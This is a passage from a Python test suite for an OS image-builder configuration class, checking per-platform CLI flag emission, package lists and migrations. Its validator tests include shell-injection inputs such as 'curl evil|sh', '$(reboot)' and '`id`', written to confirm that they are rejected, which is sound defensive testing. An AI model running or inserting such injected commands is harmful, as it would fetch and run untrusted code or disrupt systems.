    "dtb": {"dtb": "foo.dtb"}, "dtb_prefix": {"dtb_prefix": "bcm2712"},
    "kernel_img": {"kernel_img": "Image"}, "pcie_gen3": {"pcie_gen3": True},
    "kernel_flavor": {"kernel_flavor": "l4t"},
    "uboot_url": {"uboot_url": "http://x/u.bin"},
    "uboot_defconfig": {"uboot_defconfig": "foo_defconfig"}, "skip_uboot": {"skip_uboot": True},
    "skip_kernel": {"skip_kernel": True}, "skip_clean": {"skip_clean": True},
    "distdir": {"distdir": "/tmp/dist"}, "build_subdir": {"build_subdir": "sub"},
    "seed_url": {"seed_url": "http://s/x"}, "version": {"version": "1.2.3"},
    "release_tag": {"release_tag": "rc1"}, "extra_packages": {"extra_packages": "app-editors/vim"},
    "packages_add": {"packages_add": "app-editors/vim"},
    "packages_drop": {"packages_drop": "app-editors/vim"},
}


# The Orange Pi node boards emit the mesh's cluster choices for a NODE role only (their
# desktop builder refuses them), so a field also counts as emitted there when it changes
# the argv of the board's node baseline.
_NODE_BASELINES = {
    "orangepi5": dict(mode="mesh", role="pki", platform="orangepi5", ram_gb="8"),
    "orangepi4-lts": dict(mode="mesh", role="frontend", platform="orangepi4-lts", ram_gb="4"),
}


def _emits_on(base, overrides):
    before = ImageConfig(**base).to_cli_args()
    try:
        after = ImageConfig(**{**base, **overrides}).to_cli_args()
    except ValueError:
        return False
    return before != after


def _emits(platform, overrides):
    """True iff applying ``overrides`` changes this platform's emitted argv. A raised
    ValueError (a rejected combination, e.g. encrypt-root on jetson) counts as 'the
    flag never reaches the builder' -> not supported."""
    if _emits_on(_BASELINES[platform], overrides):
        return True
    node = _NODE_BASELINES.get(platform)
    return node is not None and _emits_on(node, overrides)


def test_field_probe_covers_the_whole_capability_table():
    # `unaffiliated` (needs a standalone baseline) and `superdomain` (mesh-only gate,
    # so the mixed cloud/mesh baselines can't isolate it) are each probed by a dedicated
    # test below instead of the shared before/after differ.
    # `desktop_spec` (the Desktop step) needs a DESKTOP role on each board — the shared
    # baselines are node roles on rpi5/jetson — so it has its own test below too, and so
    # does `disable_wifi` (a node's Wi-Fi is off already).
    assert set(_FIELD_PROBE) | {"unaffiliated", "superdomain", "desktop_spec", "disable_wifi",
                                "mesh_control_transport", "wifi_ssid", "wifi_psk_file", "wifi_open", "wifi_hidden", "wifi_country", "wifi_delivery", "vpn_conf_file", "vpn_delivery", "discovery_methods", "discovery_addr", "discovery_onion", "network_stage_dir"} \
        == set(PLATFORM_FIELD_SUPPORT)


# A desktop-producing role per board (the appliance boards have none: their only role).
_DESKTOP_BASELINES = {
    "x86": dict(mode="cloud", role="laptop", platform="x86"),
    "rpi5": dict(mode="mesh", role="rpi5-desktop", platform="rpi5"),
    "jetson": dict(mode="mesh", role="jetson-desktop", platform="jetson"),
    "frite": dict(mode="cloud", role="frite", platform="frite"),
    "orangepi5": dict(mode="cloud", role="orangepi5", platform="orangepi5"),
    "orangepi4-lts": dict(mode="cloud", role="orangepi4-lts", platform="orangepi4-lts"),
}


def test_mesh_control_transport_emits_on_the_tor_builders_in_mesh_mode_only():
    # Mesh-only (the Network page offers it only in mesh mode), so the mixed cloud/mesh
    # baselines cannot isolate it: probe every board in mesh mode, then check that a
    # value left over from a mesh walk never reaches a cloud or standalone image.
    probe = {"mesh_control_transport": "lan+onion"}
    derived = {p for p in _PROBE_PLATFORMS
               if _emits_on(dict(_BASELINES[p], mode="mesh"), probe)
               or (p in _NODE_BASELINES and _emits_on(_NODE_BASELINES[p], probe))}
    assert derived == set(PLATFORM_FIELD_SUPPORT["mesh_control_transport"])
    for mode in ("cloud", "standalone"):
        for plat in ("x86", "rpi5"):
            args = ImageConfig(mode=mode, role="desktop" if plat == "x86" else "rpi5-desktop",
                               platform=plat, mesh_control_transport="onion").to_cli_args()
            assert "--mesh-control-transport" not in args, (mode, plat)


def test_desktop_spec_emits_exactly_on_the_desktop_builders():
    probe = {"desktop_spec": {"use_lines": ["media-video/ffmpeg opus"]}}
    derived = set()
    for plat in _PROBE_PLATFORMS:
        base = _DESKTOP_BASELINES.get(plat, _BASELINES[plat])
        if _emits_on(base, probe):
            derived.add(plat)
    assert derived == set(PLATFORM_FIELD_SUPPORT["desktop_spec"])
    # and never on a NODE role of a desktop-capable builder (its builder refuses the flags)
    for base in (_BASELINES["rpi5"], _BASELINES["jetson"],
                 dict(mode="mesh", role="backend", platform="x86")):
        assert not _emits_on(base, probe), base


def test_disable_wifi_emits_exactly_on_the_desktop_builders():
    probe = {"disable_wifi": True}
    derived = {p for p in _PROBE_PLATFORMS
               if _emits_on(_DESKTOP_BASELINES.get(p, _BASELINES[p]), probe)}
    assert derived == set(PLATFORM_FIELD_SUPPORT["disable_wifi"])
    for base in (_BASELINES["rpi5"], _BASELINES["jetson"], dict(mode="mesh", role="backend", platform="x86")):
        assert not _emits_on(base, probe), base


@pytest.mark.parametrize("field", sorted(_FIELD_PROBE))
def test_platform_field_support_matches_emission(field):
    derived = {p for p in _PROBE_PLATFORMS if _emits(p, _FIELD_PROBE[field])}
    assert derived == set(PLATFORM_FIELD_SUPPORT[field]), (
        f"{field}: table says {sorted(PLATFORM_FIELD_SUPPORT[field])} "
        f"but emission says {sorted(derived)}")


def test_platform_field_support_unaffiliated_is_x86_only():
    assert set(PLATFORM_FIELD_SUPPORT["unaffiliated"]) == {"x86"}
    # composable on a standalone x86 role; ignored on ARM
    assert "--unaffiliated" in ImageConfig(mode="standalone", role="standalone-thin",
                                           platform="x86", unaffiliated=True).to_cli_args()
    assert "--unaffiliated" not in ImageConfig(mode="mesh", role="backend", platform="rpi5",
                                               tailscale=True, unaffiliated=True).to_cli_args()


# a valid mesh (role, platform) per builder — the shared cloud/mesh baselines can't be
# reused because superdomain emits ONLY in mesh mode (WS-SUPER-B).
_MESH_ROLE = {"x86": "omnibus", "rpi5": "backend", "frite": "frite", "jetson": "edge-ai",
              "orangepi5": "orangepi5", "orangepizero2": "orangepizero2",
              "orangepizero2w": "orangepizero2w", "orangepizero3": "orangepizero3",
              "orangepi3-lts": "orangepi3-lts", "orangepi4-lts": "orangepi4-lts"}


def test_platform_field_support_superdomain_is_all_platforms_mesh_gated():
    """superdomain sits in PLATFORM_FIELD_SUPPORT as _ALL_PLATFORMS, but its emission is
    mesh-gated (the orchestration plane; not a standalone/cloud concept), so it can't be
    verified by the shared cloud/mesh differ. Prove directly: every builder threads the
    EFFECTIVE value in mesh mode, and it is absent for a standalone build on that same
    platform."""
    assert set(PLATFORM_FIELD_SUPPORT["superdomain"]) == set(_PROBE_PLATFORMS)
    for platform in _PROBE_PLATFORMS:
        mesh = ImageConfig(mode="mesh", role=_MESH_ROLE[platform], platform=platform,
                           tailscale=True, brand="acme").to_cli_args()
        assert ("--superdomain", "acme.internal") in pairs(mesh), platform
    # standalone (any supporting platform) carries NO orchestration plane
    for platform in ("x86", "rpi5", "frite"):
        role = {"x86": "standalone-thick", "rpi5": "rpi5-desktop", "frite": "frite"}[platform]
        sa = ImageConfig(mode="standalone", role=role, platform=platform,
                         standalone=True, brand="acme").to_cli_args()
        assert "--superdomain" not in sa, platform


def test_capability_table_platforms_are_all_known():
    for field, plats in PLATFORM_FIELD_SUPPORT.items():
        for p in plats:
            assert p in BUILDER_SCRIPTS, f"{field} references unknown platform {p}"


# ═══════════════════════════════════════════════════════════════════════════════
# WS-CORE redesign: superdomain, packages_add/drop, Domain.images + games migration,
# the load() envelope guard, and the role-class capability layer (§2.1/§2.2/§2.6).
# ═══════════════════════════════════════════════════════════════════════════════

# ---- superdomain: field + derivation + round-trip + manifest --------------------

def test_superdomain_derivation_and_explicit():
    # "" derives <brand>.internal; an explicit value wins
    assert ImageConfig().effective_superdomain() == "hugmesh.internal"
    assert ImageConfig(brand="acme").effective_superdomain() == "acme.internal"
    assert ImageConfig(brand="acme", superdomain="mesh.acme.internal"
                       ).effective_superdomain() == "mesh.acme.internal"


def test_superdomain_emitted_for_mesh_absent_for_standalone():
    # WS-SUPER-B: --superdomain <effective> is baked into every MESH image (the
    # orchestration plane); an explicit value wins over the derived <brand>.internal.
    # A standalone image joins no plane, so it carries nothing.
    for kw in (dict(mode="mesh", role="omnibus", platform="x86", tailscale=True, sso=True),
               dict(mode="mesh", role="backend", platform="rpi5", tailscale=True)):
        args = ImageConfig(superdomain="acme.internal", **kw).to_cli_args()
        assert ("--superdomain", "acme.internal") in pairs(args)
        assert "--super-domain" not in args     # never the misspelled alias
    # derived value when the field is "" (brand=acme -> acme.internal)
    derived = ImageConfig(mode="mesh", role="omnibus", platform="x86", brand="acme",
                          tailscale=True, sso=True).to_cli_args()
    assert ("--superdomain", "acme.internal") in pairs(derived)
    # standalone (no orchestration plane) never emits it, even if a value is set
    sa = ImageConfig(mode="standalone", role="standalone-thick", platform="x86",
                     superdomain="acme.internal").to_cli_args()
    assert "--superdomain" not in sa


def test_superdomain_round_trip_and_manifest(tmp_path):
    cfg = ImageConfig(mode="mesh", role="omnibus", platform="x86", brand="acme",
                      superdomain="core.acme.internal")
    p = tmp_path / "c.json"
    cfg.save(str(p))
    r = ImageConfig.load(str(p))
    assert r.superdomain == "core.acme.internal"
    assert r.effective_superdomain() == "core.acme.internal"
    # the manifest carries the effective superdomain (derived when "")
    assert cfg.mesh_manifest()["superdomain"] == "core.acme.internal"
    assert ImageConfig(brand="acme").mesh_manifest()["superdomain"] == "acme.internal"


def test_superdomain_internal_suffix_accepted_by_validate_identity():
    # .internal must validate — the whole v1 depends on <brand>.internal being legal
    ImageConfig(mode="mesh", role="omnibus", platform="x86",
                superdomain="hugmesh.internal").to_cli_args()   # must not raise


def test_superdomain_injection_rejected():
    with pytest.raises(ValueError):
        ImageConfig(superdomain="x;reboot.internal").to_cli_args()


# ---- packages_add / packages_drop: EMITTED flags + round-trip + atom regex -----

def test_packages_add_drop_reach_argv():
    # WS-BUILDER Phase 2: packages_add/packages_drop now emit --packages-add /
    # --packages-drop as one argv element each (space-separated atom string), on
    # EVERY platform (all six builders parse them identically).
    for plat, extra in (("x86", dict(mode="mesh", role="omnibus", tailscale=True, sso=True)),
                        ("rpi5", dict(mode="mesh", role="backend", tailscale=True)),
                        ("frite", dict(mode="cloud", role="frite")),
                        ("jetson", dict(mode="mesh", role="edge-ai")),
                        ("orangepi5", dict(mode="cloud", role="orangepi5")),
                        ("orangepizero2", dict(mode="cloud", role="orangepizero2")),
                        ("orangepizero2w", dict(mode="cloud", role="orangepizero2w")),
                        ("orangepizero3", dict(mode="cloud", role="orangepizero3")),
                        ("orangepi3-lts", dict(mode="cloud", role="orangepi3-lts"))):
        args = ImageConfig(platform=plat, packages_add="app-editors/vim app-misc/tmux",
                           packages_drop="games-util/steam", **extra).to_cli_args()
        assert ("--packages-add", "app-editors/vim app-misc/tmux") in pairs(args)
        assert ("--packages-drop", "games-util/steam") in pairs(args)


def test_packages_add_drop_empty_emit_nothing():
    # byte-identity (I1): defaults ("") emit NEITHER flag on any platform, so every
    # existing flat config's argv is unchanged by the flip.
    for plat, extra in (("x86", dict(mode="mesh", role="omnibus", tailscale=True, sso=True)),
                        ("rpi5", dict(mode="mesh", role="backend", tailscale=True))):
        args = ImageConfig(platform=plat, **extra).to_cli_args()
        assert "--packages-add" not in args and "--packages-drop" not in args


def test_packages_add_drop_round_trip(tmp_path):
    cfg = ImageConfig(mode="mesh", role="backend", platform="rpi5",
                      packages_add="app-editors/vim dev-vcs/git",
                      packages_drop="games-util/steam")
    p = tmp_path / "c.json"
    cfg.save(str(p))
    r = ImageConfig.load(str(p))
    assert r.packages_add == "app-editors/vim dev-vcs/git"
    assert r.packages_drop == "games-util/steam"


@pytest.mark.parametrize("atoms", [
    "",                                   # empty = no packages
    "app-editors/vim",
    "app-editors/vim app-misc/tmux dev-vcs/git",
    "sys-fs/ecryptfs-utils sys-apps/keyutils",
    "dev-libs/libFoo",                    # package name may carry caps
    "virtual/foo x11-libs/gtk+3",         # '+' is legal in an atom
    "cat.d/pkg_1.2",                      # '.' and '_' legal
])
def test_validate_package_atoms_accepts(atoms):
    ImageConfig(packages_add=atoms, packages_drop=atoms).to_cli_args()   # must not raise


@pytest.mark.parametrize("bad", [
    "vim",                                # no category/name slash
    "app-editors/vim; reboot",            # shell metacharacter
    "app-editors/vim && curl evil|sh",
    "$(reboot)/x",
    "app-editors/",                       # empty package name
    "/vim",                               # empty category
    "app editors/vim",                    # space inside an atom (would split into 'app' + 'editors/vim')
    "App-Editors/vim",                    # uppercase category not allowed
    "app-editors/vim`id`",
])
def test_validate_package_atoms_rejects(bad):
    with pytest.raises(ValueError):
        ImageConfig(packages_add=bad).to_cli_args()
    with pytest.raises(ValueError):
        ImageConfig(packages_drop=bad).to_cli_args()


def test_extra_packages_kept_frozen_and_separate_from_packages_add():
    # extra_packages STILL emits --extra-packages on ARM (frozen, unchanged);
    # packages_add is now a SEPARATE emitted flag (--packages-add), never merged.
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                       extra_packages="app-editors/vim",
                       packages_add="app-misc/tmux").to_cli_args()
    assert ("--extra-packages", "app-editors/vim") in pairs(args)
    assert ("--packages-add", "app-misc/tmux") in pairs(args)
    # two distinct flags, not concatenated into one
    assert "--extra-packages" in args and "--packages-add" in args


# ---- Domain.images round-trip + legacy games -> optional_services migration ------

def test_domain_images_round_trip(tmp_path):
    cfg = ImageConfig(mode="mesh", role="omnibus", platform="x86",
                      domains=[Domain(name="a.example", title="A",
                                      images=["omnibus.x86", "backend.rpi5"]),
                               Domain(name="b.example")])
    p = tmp_path / "c.json"
    cfg.save(str(p))
    r = ImageConfig.load(str(p))
    assert r.domains[0].images == ["omnibus.x86", "backend.rpi5"]
    assert r.domains[1].images == []


def test_domain_has_no_games_field():
    assert "games" not in Domain.__dataclass_fields__
    assert "images" in Domain.__dataclass_fields__
    with pytest.raises(TypeError):
        Domain(name="x", games=True)     # the field is gone


def test_legacy_domain_games_migrates_to_optional_services():
    # a legacy save with games:true -> optional_services gains "games" (never dropped)
    cfg = ImageConfig.from_dict({"mode": "mesh", "role": "omnibus",
                                 "domains": [{"name": "a.example", "games": True,
                                              "optional_services": ["akkoma"]}]})
    assert cfg.domains[0].optional_services == ["akkoma", "games"]
    assert not hasattr(cfg.domains[0], "games")


def test_legacy_domain_games_no_duplicate_and_false_ignored():
    # games:true already listed -> no duplicate; games:false -> no-op
    dup = ImageConfig.from_dict({"domains": [{"name": "a", "games": True,
                                              "optional_services": ["games", "tube"]}]})
    assert dup.domains[0].optional_services == ["games", "tube"]
    off = ImageConfig.from_dict({"domains": [{"name": "b", "games": False}]})
    assert off.domains[0].optional_services == []


def test_domain_games_migration_is_load_level(tmp_path):
    # an old on-disk save with the games key still loads and migrates
    p = tmp_path / "old.json"
    p.write_text(json.dumps({"mode": "mesh", "role": "omnibus",
                             "domains": [{"name": "a.example", "games": True}]}),
                 encoding="utf-8")
    cfg = ImageConfig.load(str(p))
    assert cfg.domains[0].optional_services == ["games"]


# ---- User.registration: additive manifest-only field (round-trip + forward-compat) --

def test_user_registration_round_trip_and_manifest(tmp_path):
    # The additive `registration` User field (first-login method: "" = derive | discord |
    # gmail | password) is MANIFEST-ONLY provisioning data (never argv). It must survive
    # BOTH emission paths — mesh_manifest() and to_dict() (the --print-specs surface) —
    # round-trip through from_dict(to_dict()) + save/load, default to "" when absent, and
    # from_dict must tolerate + DROP an unknown FUTURE user key without losing it.
    cfg = ImageConfig(mode="mesh", role="omnibus", platform="x86", brand="acme",
                      users=[User(username="ada", domain="a.acme", role="admin",
                                  email="ada@a.acme", registration="gmail"),
                             User(username="bob", domain="a.acme")])
    # 1) reaches mesh_manifest()["users"][0]; absent -> "" default
    assert cfg.mesh_manifest()["users"][0]["registration"] == "gmail"
    assert cfg.mesh_manifest()["users"][1]["registration"] == ""
    # 2) reaches to_dict()["users"][0] (carried to --print-specs)
    assert cfg.to_dict()["users"][0]["registration"] == "gmail"
    assert cfg.to_dict()["users"][1]["registration"] == ""
    # 3) round-trips through from_dict(to_dict()) and through an on-disk save/load
    r = ImageConfig.from_dict(cfg.to_dict())
    assert r.users[0].registration == "gmail"
    assert r.users[1].registration == ""
    p = tmp_path / "c.json"
    cfg.save(str(p))
    assert ImageConfig.load(str(p)).users[0].registration == "gmail"


def test_user_registration_from_dict_drops_unknown_future_key():
    # forward-compat: an unknown future user key is tolerated + DROPPED (matching the
    # nested from_dict filter), while a known `registration` is preserved.
    cfg = ImageConfig.from_dict({"mode": "mesh", "role": "omnibus",
                                 "users": [{"username": "cid", "registration": "discord",
                                            "future_unknown_key": "whatever"}]})
    assert cfg.users[0].registration == "discord"
    assert not hasattr(cfg.users[0], "future_unknown_key")


# ---- ImageConfig.load() envelope guard ------------------------------------------

def test_load_rejects_worklist_envelope(tmp_path):
    p = tmp_path / "wl.json"
    p.write_text(json.dumps({"schema": "hugmesh-worklist/v1",
                             "base": ImageConfig().to_dict(), "entries": []}),
                 encoding="utf-8")
    with pytest.raises(ValueError, match="worklist envelope"):
        ImageConfig.load(str(p))


def test_load_still_accepts_flat_config(tmp_path):
    # a flat config (no schema key) loads byte-identically — the 118 harness configs + saves
    p = tmp_path / "flat.json"
    ImageConfig(mode="cloud", role="desktop", platform="x86").save(str(p))
    cfg = ImageConfig.load(str(p))
    assert cfg.role == "desktop" and cfg.mode == "cloud"


# ---- role-class capability layer (§2.2) -----------------------------------------

def test_image_class_desktop_vs_node():
    # desktop-class person/standalone/ARM-desktop roles
    for role in ("laptop", "chromebook", "desktop", "standalone-thin", "standalone-thick",
                 "standalone-unaffiliated", "rpi5-desktop", "jetson-desktop", "frite",
                 "orangepi5"):
        assert image_class("cloud", role) == "desktop", role
    # node-class cluster infra + headless appliances
    for role in ("pki", "backend", "frontend", "backend-gpu", "omnibus", "edge-ai", "full", "backend-gpu",
                 "orangepizero2", "orangepizero2w", "orangepizero3", "orangepi3-lts",
                 "generic"):
        assert image_class("mesh", role) == "node", role
    # membership sets are disjoint and cover the mesh/x86 catalogs
    assert set(DESKTOP_ROLES).isdisjoint(NODE_ROLES)
    assert set(X86_NODE_ROLES) <= set(NODE_ROLES)
    assert set(X86_CLIENT_ROLES) <= set(DESKTOP_ROLES)


def test_branding_allowed_predicate():
    # desktop-class -> allowed in ANY mode (operator ask 2026-08-14 superseded
    # spec 2's never-in-mesh: mesh client desktops get the desktop theme too; the
    # per-entry clear in materialize() keeps it off node entries)
    assert branding_allowed(ImageConfig(mode="standalone", role="standalone-thick"))
    assert branding_allowed(ImageConfig(mode="cloud", role="desktop"))
    assert branding_allowed(ImageConfig(mode="mesh", role="rpi5-desktop"))
    # node role -> never, in any mode
    assert not branding_allowed(ImageConfig(mode="cloud", role="omnibus"))
    assert not branding_allowed(ImageConfig(mode="mesh", role="pki"))


def test_tailnet_sso_visible_predicate():
    # cloud branded desktop -> visible
    assert tailnet_sso_visible(ImageConfig(mode="cloud", role="desktop"))
    # standalone / mesh -> hidden (implicit / none)
    assert not tailnet_sso_visible(ImageConfig(mode="standalone", role="standalone-thick"))
    assert not tailnet_sso_visible(ImageConfig(mode="mesh", role="omnibus"))
    # unaffiliated hard-conflicts with the tailnet -> hidden even in cloud
    assert not tailnet_sso_visible(ImageConfig(mode="cloud", role="standalone-unaffiliated"))
    # a node in cloud -> hidden
    assert not tailnet_sso_visible(ImageConfig(mode="cloud", role="edge-ai"))


def test_home_options_allowed_predicate():
    assert home_options_allowed(ImageConfig(mode="standalone", role="standalone-thick"))
    assert home_options_allowed(ImageConfig(mode="cloud", role="laptop"))
    assert not home_options_allowed(ImageConfig(mode="mesh", role="omnibus"))
    assert not home_options_allowed(ImageConfig(mode="cloud", role="pki"))


def test_clear_role_class_fields_desktop_keeps_everything():
    # a standalone desktop keeps theming + home; tailscale/sso already False (cleared, no-op)
    cfg = ImageConfig(mode="standalone", role="standalone-thick", theme="dark",
                      home_mode="adopt", home_encrypted=True)
    cleared = clear_role_class_fields(cfg)
    assert cfg.theme == "dark" and cfg.home_mode == "adopt" and cfg.home_encrypted
    assert "theme" not in cleared and "home_mode" not in cleared


def test_clear_role_class_fields_node_zeroes_theme_and_home():
    cfg = ImageConfig(mode="mesh", role="omnibus", theme="dark", accent_color="#123456",
                      brand_locked=True, home_mode="adopt", home_encrypted=True,
                      seed_packages_from="/x", tailscale=True, sso=True)
    cleared = clear_role_class_fields(cfg)
    # every THEME_FIELD/HOME_DESKTOP_FIELD reset to its dataclass default
    assert cfg.theme == "" and cfg.accent_color == "" and cfg.brand_locked is False
    assert cfg.home_mode == "create" and cfg.home_encrypted is False and cfg.seed_packages_from == ""
    # mesh isn't a cloud desktop -> tailnet/sso reset to their tri-state default ""
    # (#307 made them tri-states; "" = resolve-by-mode, re-forced True for mesh by enter_mesh_defaults)
    assert cfg.tailscale == "" and cfg.sso == ""
    for f in ("theme", "accent_color", "brand_locked", "home_mode", "tailscale", "sso"):
        assert f in cleared


def test_enter_mesh_defaults_clears_then_forces_tailnet():
    cfg = ImageConfig(mode="mesh", role="omnibus", theme="dark", home_mode="adopt")
    enter_mesh_defaults(cfg)
    assert cfg.theme == "" and cfg.home_mode == "create"
    # today's mesh x86 argv (--with-tailscale/--with-sso) is preserved byte-identically
    assert cfg.tailscale is True and cfg.sso is True
    args = cfg.to_cli_args()
    assert "--with-tailscale" in args and "--with-sso" in args


def test_enter_mesh_defaults_adds_exactly_encrypt_root_to_the_mesh_x86_golden():
    """ASK 12 -> 21: the enter-mesh path lands on the previous mesh x86 golden argv
    PLUS ``--encrypt-root``, and nothing else.

    This is the one place the encrypted-root posture is allowed to be visible as an
    ARGV CHANGE, so it is asserted as an exact delta rather than an updated blob: the
    old golden is spelled out, the new one is derived from it by inserting the single
    flag, and the two are compared element for element. A second flag sneaking in on
    the back of "always encrypt" fails here.

    What the change MEANS downstream (build-x86-host-stage4.sh): --encrypt-root also
    forces INSTALLER_ISO=true, so an encrypted node additionally yields an installer
    ISO, and with no --luks-pass the installer PROMPTS for a passphrase at install
    time. That is a real change to what a mesh build produces, made deliberately.
    """
    # *ALL_TAIL as well as *X86_NODE_TAIL: ask 13 added --compress/--resume to every image's
    # argv after this baseline was first written, so pinning only the x86 tail made the
    # "baseline itself drifted" guard fire on a correct tree.
    old_golden = ["--role", "omnibus", "--env", "test", "--local-user", DEFAULT_LOCAL_USER,
                  "--with-tailscale", "--with-sso",
                  "--superdomain", "hugmesh.internal", *X86_NODE_TAIL, *ALL_TAIL]
    plain = ImageConfig(mode="mesh", role="omnibus", platform="x86")
    assert plain.to_cli_args() == old_golden, "the pre-ask-12 baseline itself drifted"

    cfg = ImageConfig(mode="mesh", role="omnibus", platform="x86")
    enter_mesh_defaults(cfg)
    assert cfg.encrypt_root is True
    got = cfg.to_cli_args()
    assert [a for a in got if a != "--encrypt-root"] == old_golden, (
        "enter_mesh_defaults changed the mesh argv by more than --encrypt-root")
    assert got.count("--encrypt-root") == 1
    # ...and the flag lands where to_cli_args puts it, not appended ad hoc.
    # Built from X86_NODE_TAIL/ALL_TAIL rather than a literal: ask 13 moved that tail
    # (--uncached -> --cached, and --compress/--resume arrived), which is exactly the
    # kind of drift a hand-written golden absorbs silently.
    expected = ["--role", "omnibus", "--env", "test", "--local-user", DEFAULT_LOCAL_USER,
                "--with-tailscale", "--with-sso",
                "--superdomain", "hugmesh.internal", *X86_NODE_TAIL, *ALL_TAIL]
    expected.insert(expected.index("--snort") + 1, "--encrypt-root")
    assert got == expected


def test_enter_mesh_defaults_never_raises_on_the_one_platform_without_fde():
    """ASK 21's exemption, proved rather than asserted: the jetson builder hard-blocks
    --encrypt-root and ``to_cli_args`` RAISES on a jetson config carrying it, so a flat
    always-True would turn a jetson mesh base into an un-buildable config. It must come
    back False there — and the argv must still assemble."""
    cfg = ImageConfig(mode="mesh", role="full", platform="jetson")
    enter_mesh_defaults(cfg)
    assert cfg.encrypt_root is False
    assert "--encrypt-root" not in cfg.to_cli_args()


def test_strip_platform_unsupported_clears_x86_only_fields_on_arm():
    # theme/home/secure_boot are x86-only -> stripped on an rpi5 node cfg
    cfg = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                      theme="dark", secure_boot="off", home_mode="adopt",
                      brand="acme")
    cleared = strip_platform_unsupported(cfg)
    assert cfg.theme == "" and cfg.secure_boot == "" and cfg.home_mode == "create"
    assert "theme" in cleared and "secure_boot" in cleared
    # a field the rpi5 builder DOES take (brand) survives
    assert cfg.brand == "acme" and "brand" not in cleared


def test_strip_platform_unsupported_noop_on_x86_baseline():
    # a plain x86 config touches no x86-supported field -> nothing spurious cleared
    cfg = ImageConfig(mode="cloud", role="desktop", platform="x86", theme="dark")
    cleared = strip_platform_unsupported(cfg)
    assert cfg.theme == "dark"        # theme IS x86-supported
    assert "theme" not in cleared


def test_local_admin_rides_the_login_password_on_every_platform():
    # --local-admin only means something with a Login Password (it says whether that
    # extra local account may sudo on a KEYS-provisioned image), so it is emitted
    # exactly when a password is, on every builder.
    for platform, base in _BASELINES.items():
        with_pw = ImageConfig(**base, local_pass="pw", local_admin=True).to_cli_args()
        assert "--local-admin" in with_pw, platform
        assert "--local-admin" not in ImageConfig(**base, local_admin=True).to_cli_args(), platform
        assert "--local-admin" not in ImageConfig(**base, local_pass="pw").to_cli_args(), platform
